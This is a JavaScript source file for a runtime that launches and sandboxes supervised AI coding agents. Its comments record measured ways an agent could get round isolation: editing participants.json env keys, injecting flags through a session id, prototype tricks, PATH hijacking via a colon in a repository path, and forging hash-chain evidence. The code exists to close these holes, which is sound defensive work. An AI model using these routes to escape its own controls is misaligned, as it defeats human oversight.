 * EXPORTED, AND THAT IS THE POINT. This used to be one interpolation inside
 * `launch()` with no seam, so the adversarial test that found the defect below
 * had to COPY THE LINE to grade it. A test that copies the source line is a
 * second list for one question, which is the defect this codebase has spent the
 * day removing. Now the test drives this, and a change here cannot pass because
 * the copy beside it was not updated.
 *
 * MEASURED 2026-09-18 on a repository at `<tmp>/re:po`:
 *
 *     PATH   <tmp>/re:po/.stwin/bin:/usr/bin:/bin
 *     split  ["<tmp>/re", "po/.stwin/bin", "/usr/bin", "/bin"]
 *
 * PATH is colon-delimited and has NO escaping rule, so a directory whose name
 * contains a colon is not mis-encoded — it is unrepresentable. Two consequences,
 * and the runtime could see neither, because `installParticipantBin` SUCCEEDED
 * and `launch()`'s catch never fired: the bare `stwin` the hook admits stops
 * resolving, which is the whole incident this path exists to end; and the
 * split's tail is a RELATIVE entry that the shell resolves against the child's
 * cwd — the repository — so a plain in-tree `file.write` the policy ALLOWs puts
 * a `uname` or a `git` on the participant's own PATH.
 *
 * The surrounding code was careful about the neighbouring hazards — `shQuote`
 * for a space or a quote inside the shim, `_PATH_DEFPATH` for an absent PATH —
 * and did not look at the delimiter of the variable it was assigning.
 *
 * So the runtime refuses to CLAIM an install it cannot make. It does not fail
 * the launch: a mission that cannot self-repair is worse than no mission, but it
 * is much better than one whose PATH the participant owns.
 */
export function participantPath(binDir, inherited) {
  if (String(binDir).includes(":")) {
    return {
      refused: true,
      value: inherited,
      why: `this repository's path contains a colon (${binDir}), and PATH is colon-delimited, so the `
        + "runtime cannot put its own bin directory on the participant's PATH — the shell would read "
        + "it as two entries, the second relative to the repository and writable by the participant. "
        + "`stwin repair` and the `stwin` reads will not resolve for this launch.",
      remedy: "move or clone the repository to a path with no colon in it.",
    };
  }
  return { refused: false, value: `${binDir}:${inherited || "/usr/bin:/bin"}` };
}

export function launch(adapter, { repo, missionId, briefPath, briefText, goal, script, fencingToken, env = {}, stdio = "inherit", resumeSessionId = null, credentialHorizonMs = null, processGroup = false }) {
  const vars = { BRIEF: briefText ?? "", BRIEF_PATH: briefPath ?? "", MISSION: missionId, REPO: repo, GOAL: goal ?? "", SCRIPT: script ?? "" };
  const argv = expand(adapter.args || [], vars);
  // cursor-agent only: the worktree root is not always the gitdir. See
  // `gitMetadataOutsideWorkspace`. Inserted before `${BRIEF}` — flags after
  // the prompt are not flags. Omitted on a normal clone.
  if (adapter.command === "cursor-agent") {
    const extra = gitMetadataOutsideWorkspace(repo).flatMap((d) => ["--add-dir", d]);
    if (extra.length) {
      const briefIdx = argv.indexOf(briefText ?? "");
      const at = briefIdx >= 0 ? briefIdx : argv.length;
      argv.splice(at, 0, ...extra);
    }
  }
  const delivery = adapter.brief || "env";

  // ── SESSION CONTINUITY, and the two things it may never do ────────────────
  //
  // A resumed launch continues the tool's own conversation instead of paying a
  // cold context. Twelve launches per mission, each cold, is the status quo.
  //
  // 1. IT DOES NOT REPLACE THE BRIEF. The recompiled brief is still `${BRIEF}`
  //    in `argv` above, still the prompt of this launch, on the resumed path
  //    exactly as on the cold one. A resume ADDS prior context to a fresh
  //    instruction; it never substitutes for one. That is what keeps a stale
  //    session from silently deciding what this launch is about — and it is why
  //    the flag is appended here, after expansion, rather than replacing it.
  //
  // 2. IT DOES NOT BYPASS THE COMPREHENSION GATE. `admit()` runs per launch,
  //    ahead of this function, and neither reads nor is reachable from a session
  //    id. There is no path from a carried session to a gate that was not run.
  //
  // WHOSE decision it is to resume at all is the supervisor's (see
  // `shouldResume` in src/supervise.js) — this function only executes it, and
  // only for an adapter that DECLARES it takes a resume flag. An adapter that
  // does not is launched cold whatever is offered, because appending an
  // undeclared flag to a vendor CLI is guessing.
  //
  // `isSessionId` is not decoration. The value originates in the SUPERVISED
  // process's own stdout, and it is about to become an argv word. `spawn`
  // without a shell stops it becoming a second command; nothing but this stops
  // it becoming a second FLAG — `--dangerously-skip-permissions` is a perfectly
  // good string, and a worker that can choose its successor's flags is a worker
  // that can disarm what watches it.
  if (resumeSessionId && adapter.resume?.flag && isSessionId(resumeSessionId)) {
    argv.push(String(adapter.resume.flag), String(resumeSessionId));
  }

  // Build env first, then scrub runtime secret pointers, then (for Claude CLI)
  // strip API keys so Max/Pro OAuth wins.
  // A stray ANTHROPIC_API_KEY in an IDE shell bills the empty API wallet and
  // surfaces as "Credit balance is too low" despite a working subscription.
  //
  // WHAT THE PARTICIPANT MAY CONTRIBUTE, and what it may not.
  //
  // `adapter.env` comes from `participants.json`, in the tree the participant
  // edits, and `ParticipantRegistry.load` pushes an entry under an unused id
  // through verbatim (`else merged.push(a)`). Everything below this line then
  // reads its own decisions out of the merged object:
  //
  //     assertParticipantIsolation(spawnEnv)   STWIN_ALLOW_SAME_UID_PARTICIPANT,
  //                                            STWIN_REQUIRE_PARTICIPANT_ISOLATION,
  //                                            STWIN_PARTICIPANT_USER,
  //                                            STWIN_PARTICIPANT_SAME_UID,
  //                                            STWIN_DEFAULT_PARTICIPANT_USER
  //     resolveParticipantSpawn(…, spawnEnv)   STWIN_PARTICIPANT_SANDBOX
  //
  // MEASURED, before this line existed: with isolation required and no
  // participant user resolvable, the control arm was REFUSED
  // (`PARTICIPANT_ISOLATION`) and the same adapter carrying
  // `env: {"STWIN_ALLOW_SAME_UID_PARTICIPANT":"1"}` LAUNCHED. One key, in one
  // JSON file in the participant's own working tree, was the whole difference.
  // The sandbox half is the same shape: `{"STWIN_PARTICIPANT_SANDBOX":"0"}`
  // turned `spawnMode: "sandbox"` into `spawnMode: "direct"`.
  //
  // The fix shape already exists eight lines below, in this same literal:
  // `STWIN_REPO`, `STWIN_MISSION`, `STWIN_BRIEF`, `STWIN_AS` and
  // `STWIN_FENCING_TOKEN` are assigned AFTER the spread, so an adapter cannot
  // lie about which repository it is in or who it is. The isolation controls
  // are READ before any such precedence exists. This gives every name the
  // runtime reads a decision from that same precedence, at the one point the
  // participant's contribution enters. `RUNTIME_CONTROLLED_ENV` is the list,
  // and it is a LIST rather than the `STWIN_` prefix for a measured reason
  // recorded there.
  //
  // STRIPPED, not refused, and the difference is deliberate: an adapter that
  // sets `STWIN_REPO` is asking for something it already cannot have, and
  // refusing the launch would turn a no-op into an outage. What it may never do
  // is have the value READ. Nothing outside that list is touched —
  // `CLAUDE_PROJECT_DIR` still reaches the child, because that one is
  // `governed()`'s to refuse, and refusing it here too would hide which guard
  // is load-bearing.
  //
  // Rule 11 — the inputs that make this stop being a strip: an `adapter.env`
  // that is not an object (a string spreads into index keys, `null` throws),
  // and a lowercase spelling of a name this runtime reads. Both are handled in
  // `participantContributedEnv`, and both are measured.
  const contributed = participantContributedEnv(adapter.env);

  let spawnEnv = {
    ...process.env,
    ...contributed.env,
    ...env,
    STWIN_REPO: repo,
    STWIN_MISSION: missionId,
    STWIN_BRIEF: briefPath ?? "",
    STWIN_AS: adapter.id,
    // The lease generation this participant was admitted under. Every write
    // its CLI makes carries this, so a participant that was superseded while
    // it was busy is refused by the ledger instead of racing the successor.
    // It comes from the admission, never from the log at write time — a token
    // read from the log just before appending always equals the frontier and
    // could never refuse anything.
    ...(fencingToken !== undefined ? { STWIN_FENCING_TOKEN: String(fencingToken) } : {}),
  };

  // NO REPORT SURVIVES A LAUNCH THAT DID NOT MAKE IT.
  //
  // After the merge, so it clears what `process.env` inherited AND what
  // `adapter.env` contributed; before the first assignment, so every `if (…)`
  // below writes onto a blank slate. See RUNTIME_AUTHORED_REPORTS above for the
  // measurement — 7 of 12 reached the child from an outer launch, two of them
  // contradicting a name this launch had just written truthfully.
  for (const name of RUNTIME_AUTHORED_REPORTS) delete spawnEnv[name];

  // The token is authored INSIDE the literal above — after the spread, which is
  // the property that already stops an adapter forging it — so an unconditional
  // clear here would delete the one this launch just earned. Measured, by making
  // exactly that mistake: "token 7 given, stale 99 inherited" went from "7" to
  // null, and a fenced participant became an unfenced one.
  //
  // The condition mirrors the literal's, deliberately and visibly: this clears
  // ONLY when the launch authored no token, which is the case where whatever is
  // present came from somewhere else.
  if (fencingToken === undefined) {
    for (const name of LAUNCH_SCOPED_CONTROLS) delete spawnEnv[name];
  }

  // Same treatment, its own condition — see CHANNEL_SCOPED_CONTROLS above for
  // why an inherited channel address is a live capability rather than a stale
  // label, and why the test is per name.
  for (const name of CHANNEL_SCOPED_CONTROLS) {
    if (env[name] == null) delete spawnEnv[name];
  }

  // BOTH REPORTS ARE ASSIGNED OR DELETED, NEVER LEFT ALONE.
  //
  // `if (length)` alone was not enough, and the reason is not the participant —
  // that route is closed one layer earlier now, because both names are on
  // RUNTIME_CONTROLLED_ENV and the strip refuses them. It is INHERITANCE. The
  // merge above is `{ ...process.env, ...contributed.env, ...env }`, and the
  // strip filters `adapter.env` only, so a report already in the RUNTIME's own
  // environment — a nested launch, a fleet stream, an operator who exported it —
  // walks straight through. Measured, on a launch that refused nothing:
  //
  //   process.env STWIN_REFUSED_PARTICIPANT_ENV = "STWIN_KEY_HOME,STWIN_CAPABILITY"
  //     -> the child read that. A refusal report for refusals that did not
  //        happen on this launch.
  //
  // Deleting on the empty case makes ABSENCE mean "the runtime found nothing"
  // rather than "nobody has written here yet", which is the only reading under
  // which the variable's presence is evidence. The two reports are the same
  // shape on purpose: two variables answering the same question in two shapes is
  // how the next reader gets one of them wrong.
  if (contributed.refused.length) {
    spawnEnv.STWIN_REFUSED_PARTICIPANT_ENV = contributed.refused.join(",");
  }

  // THE ATTEMPT THE STRIP NEUTRALISED, TOLD TO THE CHILD.
  //
  // `participantContributedEnv` reports a control name the participant reached
  // for through the `__proto__` VALUE rather than through a key
  // (src/participant-isolate.js). Containment is complete without this line —
  // the name is neutralised and never answers — but containment without a
  // record is a silent success: the value is gone and nothing a reader looks at
  // can say the participant tried. A deliberate prototype trick is not
  // carelessness, and an evidence product should be able to name it.
  //
  // Same shape as the refusal above, for the reasons stated there. This one was
  // written assign-or-delete first: copying the `if (length)` shape would have
  // let `{"STWIN_PROTOTYPE_ATTEMPT_PARTICIPANT_ENV":"none","__proto__":{…}}`
  // announce the participant's own innocence in the one case the variable exists
  // to report.
  if (contributed.attemptedViaPrototype.length) {
    spawnEnv.STWIN_PROTOTYPE_ATTEMPT_PARTICIPANT_ENV = contributed.attemptedViaPrototype.join(",");
  }

  // FS half of isolation: Runtime secret dirs 0700 before any child exists.
  hardenRuntimeSecretDirs(spawnEnv.HOME || undefined);

  // Fail closed when isolation is required, or when a participant user is set
  // but sudo -n -u cannot run (misconfigured NOPASSWD).
  //
  // `operatorEnv` and not just `spawnEnv`, for the same reason
  // `preferClaudeSubscriptionEnv` is given one twenty lines below: a gate handed
  // a single merged object cannot tell which half of it the supervised process
  // wrote, and answering `ok: true` about a boundary the participant removed is
  // rule 11 — the check did not fail, it ceased to exist. Two layers, two
  // guards (rule 6): the strip above keeps the participant's names out of the
  // merge, and this keeps the gate's answer about the operator's posture even
  // if some future caller hands it a mixed object.
  //
  // `{ ...process.env, ...env }` and not `process.env`: `env` is the RUNTIME's
  // own argument to this function. Narrowing to `process.env` would silently
  // ignore a control a caller legitimately passed.
  const operatorEnv = { ...process.env, ...env };
  const iso = assertParticipantIsolation(spawnEnv, { preflightSudo: true, operatorEnv });
  if (!iso.ok) {
    const err = new Error(`participant isolation refused: ${iso.reason}`);
    err.code = "PARTICIPANT_ISOLATION";
    throw err;
  }

  const scrubbed = scrubParticipantEnv(spawnEnv);
  spawnEnv = scrubbed.env;
  if (scrubbed.stripped.length) {
    spawnEnv.STWIN_STRIPPED_PARTICIPANT_ENV = scrubbed.stripped.join(",");
  }
  if (isClaudeCliParticipant(adapter)) {
    const beforePref = spawnEnv;
    // `operatorEnv: process.env` and not `spawnEnv`. The opt-ins below are the
    // operator's decisions about their own wallet and their own credential, and
    // `spawnEnv` already carries `...(adapter.env || {})` — which comes from
    // `participants.json`, in the tree the participant edits. An adapter under an
    // id no built-in uses is pushed through `ParticipantRegistry.load` verbatim,
    // so `env: {"STWIN_ALLOW_ANTHROPIC_API_KEY":"1"}` was a working instruction to
    // this guard to stand down. Same shape as `governance` and `unproven` a few
    // hundred lines up: the supervised process editing the thing that watches it.
    const pref = preferClaudeSubscriptionEnv(spawnEnv, { operatorEnv: process.env });
    spawnEnv = pref.env;
    if (pref.preferredSubscription) {
      spawnEnv.STWIN_STRIPPED_ANTHROPIC_API_ENV = pref.stripped.join(",");
    }
    // Where the credential is about to be SENT, said out loud either way. Silence
    // is how a redirect that had never been named in this runtime stayed unnoticed.
    if (pref.strippedBaseUrl) {
      spawnEnv.STWIN_STRIPPED_ANTHROPIC_BASE_URL = String(pref.baseUrl.host ?? pref.baseUrl.status);
      process.stderr.write(
        `  ⚠ ANTHROPIC_BASE_URL pointed at ${pref.baseUrl.host ?? "a value that does not parse as a URL"}`
        + ", not api.anthropic.com. The Anthropic credential this launch carries "
        + "would have been sent there as a bearer token, so the redirect was removed "
        + "and the launch talks to api.anthropic.com. If that gateway is deliberate, "
        + "set STWIN_ALLOW_ANTHROPIC_BASE_URL=1.\n",
      );
    } else if (pref.baseUrl.status !== "unset" && pref.baseUrl.status !== "official") {
      // Allowed, therefore chosen — and still worth a line, because what was
      // chosen is that the operator's own subscription token leaves for a third
      // party. An opt-in nobody is reminded of is an opt-in nobody revisits.
      spawnEnv.STWIN_ANTHROPIC_BASE_URL_ALLOWED = String(pref.baseUrl.host ?? pref.baseUrl.status);
      process.stderr.write(
        `  ⚠ STWIN_ALLOW_ANTHROPIC_BASE_URL is set: this launch sends its Anthropic `
        + `credential to ${pref.baseUrl.host ?? pref.baseUrl.url}.\n`,
      );
    }
    // HOW THIS CHILD AUTHENTICATES. Legal audit 2026-11-13, L-01: this block
    // used to read the operator's Claude.ai access + refresh token out of the
    // macOS keychain and inject both into the child. It no longer reads any
    // credential store. The child authenticates by an API/cloud credential the
    // operator provided, a CLAUDE_CODE_OAUTH_TOKEN the user minted themselves with
    // `claude setup-token`, or its own OS user's `claude auth login` — and
    // otherwise the launch is REFUSED, naming those three ways out.
    // `credentialHorizonMs` is no longer consulted: none of the three gives this
    // runtime an expiry to compare it to, and it reads nothing that would.
    void credentialHorizonMs;
    // The CLI that would hold the login: the adapter's own command when it IS
    // `claude` (an absolute path to it included), else `claude` from the child's
    // PATH — an adapter that wraps claude (`node`, a shell script) cannot answer
    // `auth status` itself. Wrapped exactly like the launch (sudo -u, sandbox),
    // so it is the AGENT user's login that is asked, never the operator's.
    const loginCli = /(^|[/\\])claude$/.test(String(adapter.command || "")) ? adapter.command : "claude";
    const probeSpec = resolveParticipantSpawn(loginCli, ["auth", "status"], spawnEnv);
    const probe = () => probeChildClaudeLogin(probeSpec, spawnEnv);
    let auth = resolveClaudeChildAuth(spawnEnv, { probe });
    spawnEnv = auth.env;
    if (!auth.source && pref.stripped.length) {
      // STWIN_PREFER_SUBSCRIPTION took the operator's key away and no
      // subscription way exists: give their own key back rather than refuse.
      const back = restoreStrippedApiEnv(spawnEnv, beforePref, pref.stripped);
      spawnEnv = back.env;
      if (back.refused.length) {
        process.stderr.write(
          `  ⚠ refused to restore ${back.refused.join(", ")} — `
          + "not a credential preferClaudeSubscriptionEnv removed.\n",
        );
      }
      if (back.restored.length) {
        spawnEnv.STWIN_CLAUDE_OAUTH_FALLBACK = "anthropic_api_env";
        auth = resolveClaudeChildAuth(spawnEnv, { probe });
        spawnEnv = auth.env;
      }
    }
    if (!auth.source) {
      const err = new Error(auth.refusal);
      err.code = "CLAUDE_AUTH";
      throw err;
    }
    spawnEnv.STWIN_CLAUDE_AUTH = auth.source;
    if (auth.removed.length) {
      process.stderr.write(
        `  ⚠ removed ${auth.removed.join(", ")} from this launch — a refresh token is never `
        + "forwarded to a participant.\n",
      );
    }
    if (auth.source === "unprobed_temp_home") {
      process.stderr.write(
        "  ⚠ no API key, cloud provider or CLAUDE_CODE_OAUTH_TOKEN, and this launch's HOME is a "
        + "temp directory, so the agent user's own `claude` login was NOT asked (UNVERIFIED). "
        + "The child gets no credential from stwin.\n",
      );
    }
  }

  spawnEnv.STWIN_PARTICIPANT_ISOLATION = iso.status.status;
  // Hooks under a foreign UID must escalate `stwin` back to the Runtime that
  // owns ~/.stwin/keys. Name that account explicitly — never guess from HOME.
  if (iso.status.status === "user" && iso.status.participant_user) {
    try {
      spawnEnv.STWIN_RUNTIME_USER = userInfo().username;
    } catch {
      const fallback = String(process.env.USER || process.env.LOGNAME || "").trim();
      if (fallback) spawnEnv.STWIN_RUNTIME_USER = fallback;
    }
  }

  // ── A BARE `stwin` ON THE CHILD'S PATH ────────────────────────────────────
  //
  // The hook admits `stwin repair --strategy "…"` and the `stwin` reads, by the
  // BARE name and no path — deliberately, because a path is a file the
  // participant can write. Nothing ever guaranteed that name resolved. Measured
  // 2026-09-18 on a live mission: 24 correct declarations, 24 exit 127s, twelve
  // launches, ABANDONED. See `installParticipantBin` for the whole incident.
  //
  // PREPENDED, not appended: a `stwin` already on PATH is some other install of
  // this tool, and a participant talking to a runtime that is not the one
  // governing it is the bug this line exists to stop, not a fallback.
  //
  // Non-fatal, and never silent. A repo this process cannot write is a real
  // condition (a read-only checkout, a foreign-owned tree) and it does not
  // justify refusing to start — but a launch whose participant will hit 127 the
  // first time it is refused should say so before it burns the cap, not after.
  //
  // `_PATH_DEFPATH` and not `binDir` alone when PATH is absent: `execvp` falls
  // back to `/usr/bin:/bin` for a child whose environment carries no PATH, so
  // assigning only this directory would REMOVE a search path the child used to
  // have — a fix that makes `stwin` findable by making `python3` unfindable.
  // Rule 11 in its own shape: the assignment is not wrong, it is the case
  // nobody looked at.
  if (repo) {
    try {
      const binDir = installParticipantBin(resolve(repo));
      // A COLON IS A PATH SEPARATOR, NOT A DIRECTORY NAME.
      //
      // `binDir` comes from the operator's directory layout and is interpolated
      // into a COLON-DELIMITED variable. PATH has no escaping rule, so a
      // directory whose name contains `:` is not mis-encoded — it is
      // unrepresentable. Measured 2026-09-18 on a repository at `<tmp>/re:po`:
      //
      //   PATH   <tmp>/re:po/.stwin/bin:/usr/bin:/bin
      //   split  ["<tmp>/re", "po/.stwin/bin", "/usr/bin", "/bin"]
      //
      // Two consequences and the runtime could see neither, because
      // `installParticipantBin` SUCCEEDED and the catch below never fired. The
      // bare `stwin` stops resolving, which is the incident this whole path
      // exists to end. And the split's tail is a RELATIVE entry, resolved by
      // the shell against the child's cwd — the repository — so
      // `po/.stwin/bin/uname` is an ordinary in-tree `file.write` the shipped
      // policy ALLOWs, and every later command in the mission resolves through
      // a directory the participant can write.
      //
      // The surrounding code was careful about the neighbouring hazards —
      // `shQuote` for a space or a quote inside the shim, `_PATH_DEFPATH` for an
      // absent PATH — and did not look at the delimiter of the variable it was
      // assigning. So: refuse to claim an install this runtime cannot make.
      // Warn, do not prepend a value whose first entry is not `binDir`, and let
      // the launch proceed — a mission that cannot self-repair is worse than no
      // mission, but it is better than one whose PATH the participant owns.
      const path = participantPath(binDir, spawnEnv.PATH);
      if (path.refused) process.stderr.write(`  ⚠ ${path.why}\n  → ${path.remedy}\n`);
      else spawnEnv.PATH = path.value;
    } catch (e) {
      process.stderr.write(
        `  ⚠ could not write ${join(repo, ".stwin", "bin", "stwin")} (${e.message}). `
        + "`stwin repair` and the `stwin` reads resolve through PATH only, so this "
        + "participant cannot unblock itself if the mission enters REPAIRING.\n"
        + "  → install it yourself: `npm link` or `npm i -g` from this package.\n",
      );
    }
  }

  const wrapped = resolveParticipantSpawn(adapter.command, argv, spawnEnv);

  // ── ASK WHETHER THE PARTICIPANT MAY READ ITS OWN PROGRAM ──────────────────
  //
  // Only when this launch is about to run as somebody else. `isolatedUser` is
  // null in the common case and `participantCanReadPrograms` then returns on its
  // first line without spawning anything, so an unisolated launch pays nothing.
  //
  // This is EVIDENCE, not a gate. The spawn below is unconditional and identical
  // whatever the probe says: a probe that could stop a launch would be a second
  // refusal path bolted onto the trust kernel, and one that could start a launch
  // would be a bypass of the first. It exists so that when the child dies with
  // `Cannot find module`, the supervisor can say WHOSE permission was missing
  // instead of blaming the participant for failing to start.
  //
  // `readable: null` means UNKNOWN and the old classification stands — see the
  // block above `participantCanReadPrograms`.
  //
  // THE BRIEF IS PROBED TOO, and it is not an afterthought — it is the same
  // defect in the same shape, found 2026-08-21. `product-check` P3 scaffolds its
  // mission under the operator's private TMPDIR, which on macOS is mode 0700 and
  // owned by the operator:
  //
  //     drwx------  <operator>  /var/folders/…/T/
  //
  // An isolated participant is a DIFFERENT uid, so it cannot traverse that path.
  // `existsSync(STWIN_BRIEF)` therefore answered false — not because the brief
  // was missing (it was there, 2507 bytes, written before the launch) but
  // because the participant was not allowed to look. What the operator was told
  // was:
  //
  //     no brief at STWIN_BRIEF=… — a participant is not given a transcript,
  //     it is given a brief
  //
  // …which names the runtime's own brief-writing as the suspect and sends the
  // reader to the one part of the system that was working. Two futile launches
  // later the mission is ABANDONED for "it cannot start, so retrying cannot
  // help" — true, and still about the wrong thing.
  //
  // `participantCanReadPrograms` already produces the right sentence for exactly
  // this condition, naming the uid, the path and the two ways out. It was only
  // ever asked about the program.
  const programAccess = participantCanReadPrograms(
    wrapped.isolatedUser,
    [...participantProgramPaths(adapter.command, argv), ...(briefPath ? [briefPath] : [])],
  );

  // `stdio: "pipe"` is how the supervisor CAPTURES a launch, and the naive
  // spelling of it is a hang. `spawn(…, {stdio: "pipe"})` pipes all three
  // descriptors, so a participant whose brief does NOT arrive on stdin gets an
  // open pipe nobody ever writes to or closes — and a CLI that reads stdin when
  // it finds one waits there forever, which the stall watchdog would then report
  // as a wedged model rather than as a descriptor nobody closed.
  //
  // So stdin is decided by the BRIEF DELIVERY and never by the capture mode:
  // `stdin` delivery keeps its pipe (and `child.stdin.end()` below closes it),
  // and every other delivery gets the same descriptor it had before. For
  // "inherit"/"ignore" the array is exactly what the string meant, so nothing
  // about the watched path changes.
  const io = delivery === "stdin"
    ? ["pipe", stdio, stdio]
    : [stdio === "pipe" ? "ignore" : stdio, stdio, stdio];
  const child = spawn(wrapped.command, wrapped.argv, {
    cwd: adapter.cwd ? resolve(repo, adapter.cwd) : repo,
    env: spawnEnv,
    stdio: io,
    // `processGroup`: the participant leads a process group of its own, so the
    // supervisor's stop path can SIGKILL the whole tree with `kill(-pid)`
    // instead of the one pid it spawned. Without it a stall or timeout kill hit
    // only the direct child: a tool subprocess, a backgrounded build, a writer
    // loop was reparented to pid 1 and kept writing to the checkout while the
    // ledger recorded the launch as killed. Opt-in, and the supervisor opts in:
    // a group of its own also means the terminal's Ctrl-C and hangup no longer
    // reach the participant directly, so the caller that asks for it must
    // forward them (`Supervisor.stop()` and `stwin run`'s signal handlers do).
    detached: processGroup === true,
  });

  if (delivery === "stdin" && child.stdin) {
    child.stdin.end(briefText ?? "");
  }
  return {
    child,
    argv: wrapped.argv,
    isolatedUser: wrapped.isolatedUser,
    spawnMode: wrapped.mode,
    isolation: iso.status,
    programAccess,
  };
}

/**
 * Is this adapter runnable on this machine right now?
 *
 * Checked before a mission hands over to a participant, so "claude is not
 * installed" is a refusal at handover rather than a mission that quietly
 * fails to make progress all night.
 */
/**
 * Binaries whose effects only reach the governed path through installed hooks,
 * keyed by the command actually spawned. This is what makes the check survive
 * `participants.json` renaming the adapter — see `governed()`.
 */
export const GOVERNED_COMMANDS = { claude: "hooks", "cursor-agent": "cursor-hooks" };

/**
 * Where each governance flavour is installed, and what proves it.
 *
 * A single `"hooks"` value used to mean "check `.claude/settings.json`", which
 * was fine while `claude` was the only governed binary. Adding Cursor with the
 * same value would have been the exact shape of rule 13: `governed()` would
 * answer `{ok:true}` for a Cursor participant on the strength of CLAUDE's hooks
 * being installed — a different agent, a different settings file, and nothing at
 * all watching the one about to run. A governance requirement that can be
 * satisfied by somebody else's machinery is not a requirement.
 *
 * `settings` is the file the vendor reads; `installTarget` is the argument to
 * `stwin hooks install` that writes it, so every refusal can name its own way
 * out rather than a generic one.
 */
export const GOVERNANCE_FLAVOURS = {
  hooks:          { agent: "Claude Code", settings: [".claude/settings.json", ".claude/settings.local.json"], installTarget: "--claude" },
  "cursor-hooks": { agent: "Cursor",      settings: [".cursor/hooks.json"],                                   installTarget: "--cursor" },
};

// ── HAS ANYBODY WATCHED THIS ADAPTER WORK? ───────────────────────────────────
//
// `unproven` was a hand-edited string on the adapter, and that is the whole of
// the defect: the marker that says "nobody has seen this run" was itself a
// claim nobody checked. Deleting the line turned an unwatched vendor into a
// proven one, in one keystroke, with the suite green — measured, before this
// block existed: removing `unproven:` from the `cursor` adapter changed no
// test's verdict.
//
// The rest of this runtime already refuses that shape. `governed()` does not
// ask an adapter whether it is governed, it looks for the settings file.
// `programAccess` does not ask whether the participant could read its program,
// it reads it as that user. A status field standing in for the thing it
// describes is the defect class three separate lanes found in one day.
//
// So: an adapter is proven when a RECORDED OBSERVATION says so and the LEDGER
// that observation names still backs it up. The artefact is a pointer; the
// ledger is the evidence. That ordering matters — the artefact lives in the
// tree the participant edits (the K0.2 provenance that made `requires` an
// injection vector), so it is not trusted for anything except telling this
// function where to go and look.
//
// WHAT INVALIDATES A PROOF, all of it checked below:
//   · the adapter's command or args changed        — the run proved a different
//                                                    command line than the one
//                                                    about to be spawned
//   · the declared governance changed              — proved under other hooks
//   · the ledger it names is gone, unreadable, or  — the evidence was rotated,
//     outside the repository                         moved, or points away
//   · that ledger has no ParticipantLaunchResult   — nothing launched
//     for this participant
//   · that ledger has no EffectProposed naming an  — it launched and the hook
//     effect the observation claims                  never saw a thing, which
//                                                    is the exact failure of
//                                                    the 2026-08-01 night
//   · that ledger is not a HASH CHAIN this runtime  — it is a JSON file
//     could have minted                               somebody typed
//   · the artefact does not commit to the chain     — the pointer and the
//     head it cites                                   evidence can drift apart
//
// Every one of those fails CLOSED: an observation that cannot be checked is an
// observation that does not count (§38). And a REFUSED observation is louder
// than an absent one — see `unprovenReason` — because somebody having tried to
// declare a vendor proven is information the morning wants.

/**
 * Where a recorded observation of a real run lives, relative to the repo.
 *
 * `observed/`, and deliberately NOT `.stwin/observed/`. `.stwin/*` is gitignored
 * as per-machine mission state, and this repository has already paid for that
 * exact mistake once: the self-check baseline lived there, "never left the
 * machine it was written on, so the ratchet was green in exactly one directory
 * and red in every fresh clone" (.gitignore, measured 2026-08-11). An
 * observation is not machine state — "has anyone watched Cursor honour its
 * hooks" is a fact about this software, and it must travel with the repository
 * or the flip is true for one directory on one laptop.
 *
 * KNOWN LIMIT, stated rather than implied: this directory is inside the tree a
 * participant edits, and so is the ledger copy it points at. A supervised agent
 * that wrote BOTH could declare itself proven. What that buys is a false
 * marketing claim, not a governance bypass — `governed()`, the policy engine
 * and the hook are untouched by any of it.
 *
 * THE CEILING, and it is not raised by the hash-chain verification below.
 *
 * `verifyObservedChain()` now refuses a ledger that is not chained, which is a
 * real improvement against a real attacker — but it is worth being exact about
 * WHICH attacker, because "verifies the hash chain" reads stronger than it is:
 *
 *   · The chain is UNKEYED. `hashEvent()` is an exported pure function over
 *     public data, and it ships in this repository. Anyone who can write
 *     `observed/` can also `import { hashEvent } from "./src/log.js"` and mint
 *     a chain of fifty invented events in twenty lines. Chain verification
 *     therefore proves the bytes were produced by THIS ALGORITHM. It does not
 *     prove they were produced by a RUN.
 *   · The one keyed thing in the ledger design — the head HMAC over `head.json`
 *     — cannot help here, for two independent reasons, and both are worth
 *     naming rather than being quietly worked around:
 *       1. The key lives at `~/.stwin/keys/ledger-hmac` and is MACHINE-LOCAL.
 *          Making the proof depend on it would make it verifiable on exactly
 *          one laptop — the `.stwin/selfcheck-baseline.json` disease this
 *          artefact's location was chosen to avoid. A green that travels with
 *          the repo is the entire point.
 *       2. `src/log.js`'s own threat model says the key does NOT protect
 *          against a "same-UID participant who can read ~/.stwin/keys". The
 *          observed Cursor run WAS same-uid. So for this specific evidence the
 *          head HMAC would have been signed by a key the participant could
 *          read. Its value here is exactly the value of participant isolation,
 *          and for Cursor isolation is unproven — see the adapter note.
 *
 * So, plainly: NOTHING in this repository makes a chain unforgeable, and no
 * amount of in-tree verification will, because the forger has the minting code
 * and (same-uid) the key. Only an EXTERNAL ANCHOR would — a witness outside the
 * tree the participant writes: a signature from a key the participant's uid
 * cannot read, a countersigned head published to a remote the participant
 * cannot reach, or a timestamp authority. None exists today.
 *
 * What the verification below DOES buy, stated at its true size:
 *   · a hand-written artefact is refused — the forgery now costs running code
 *     rather than typing JSON, which is the difference between an optimistic
 *     edit and a deliberate fabrication;
 *   · PARTIAL tampering of genuine evidence is refused, which is the realistic
 *     attack — appending one `hook:`-prefixed effect to a real ledger, or
 *     editing one payload field, breaks every hash after it;
 *   · the artefact commits to the chain head, so the pointer and the evidence
 *     cannot drift apart silently: changing either one requires changing both,
 *     and both are in git, where a reviewer sees one coupled diff.
 *
 * That is auditability, not unforgeability. This is evidence a human can audit
 * and a careless edit cannot survive — not evidence that resists a determined
 * forger with a shell in this directory.
 */
export function observationPath(repo, id) {
  return join(repo || "", "observed", `${String(id).replace(/[^\w.-]/g, "_")}.json`);
}

/**
 * Is this file a hash chain the ledger could have minted, and what does it say?
 *
 * The hash-chain half of `Log.verifyChain()`, over BYTES rather than over a
 * mission directory: same walk from `GENESIS`, same three checks in the same
 * order (prev linkage, sequence continuity, per-event hash), using the same
 * imported `hashEvent`. The head-HMAC half is deliberately absent — see the
 * ceiling note on `observationPath` for why it would be theatre here.
 *
 * Every failure is a VERDICT, never an exception. This parses a file out of the
 * tree a participant edits; `read()` in log.js throws `LedgerCorrupt`, which is
 * right for a mission that must stop, and wrong for a question whose honest
 * answer is "then it does not count".
 *
 * The events are returned so the caller can look for its corroboration INSIDE
 * the verified walk. That ordering is the whole point and it is easy to get
 * backwards: verifying the chain and then scanning the raw file separately
 * would let a forger append one unchained line carrying the launch, and both
 * checks would pass — the chain because it stopped before the line, the scan
 * because it never asked whether the line was chained.
 *
